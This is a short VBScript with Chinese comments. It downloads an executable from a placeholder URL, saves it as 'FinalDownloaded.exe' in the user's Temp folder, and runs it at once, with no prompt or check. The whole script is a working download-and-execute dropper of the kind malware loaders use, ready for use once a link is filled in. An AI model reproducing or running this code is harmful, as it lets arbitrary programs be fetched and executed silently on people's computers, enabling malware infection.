Dim DOWNLOAD_URL, OUT_FILE

' 定义变量
DOWNLOAD_URL = "这里是链接"
OUT_FILE = "FinalDownloaded.exe"

' 创建 HTTP 请求对象
Set x = CreateObject("MSXML2.XMLHTTP")
x.Open "GET", DOWNLOAD_URL, False
x.Send()

' 获取用户 Temp 文件夹路径并组合输出文件路径
Set w = CreateObject("WScript.Shell")
tempPath = w.ExpandEnvironmentStrings("%TEMP%") & "\" & OUT_FILE

' 创建 ADODB.Stream 对象用于保存文件
Set s = CreateObject("ADODB.Stream")
s.Open
s.Type = 1  ' adTypeBinary
s.Write x.responseBody
s.SaveToFile tempPath, 2  ' 2 = adSaveCreateOverWrite 覆盖模式
s.Close

' 运行下载的文件
w.Run tempPath, 1, False
